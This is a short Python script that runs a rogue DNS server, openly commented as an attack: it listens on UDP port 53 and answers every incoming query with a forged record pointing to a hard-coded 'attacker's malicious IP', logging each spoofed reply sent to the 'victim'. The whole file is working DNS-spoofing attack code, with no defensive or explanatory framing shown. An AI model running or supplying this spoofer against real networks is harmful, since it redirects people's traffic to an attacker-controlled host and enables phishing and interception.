from dnslib import DNSRecord, RR, A
from socket import socket, AF_INET, SOCK_DGRAM
# Attacker's malicious IP
malicious_ip = "192.168.1.100"
# Set up a UDP socket to listen for DNS queries
sock = socket(AF_INET, SOCK_DGRAM)
sock.bind(("0.0.0.0", 53))  # Bind to UDP port 53 (DNS)
while True:
    data, addr = sock.recvfrom(512)  # Receive DNS query
    dns_query = DNSRecord.parse(data)    
    # Create a DNS response with the malicious IP
    dns_response = dns_query.reply()
    dns_response.add_answer(RR(dns_query.q.qname, ttl=300, rdata=A(malicious_ip)))
    # Send the forged DNS response back to the victim
    sock.sendto(dns_response.pack(), addr)
    print(f"Sent malicious DNS response to {addr}")
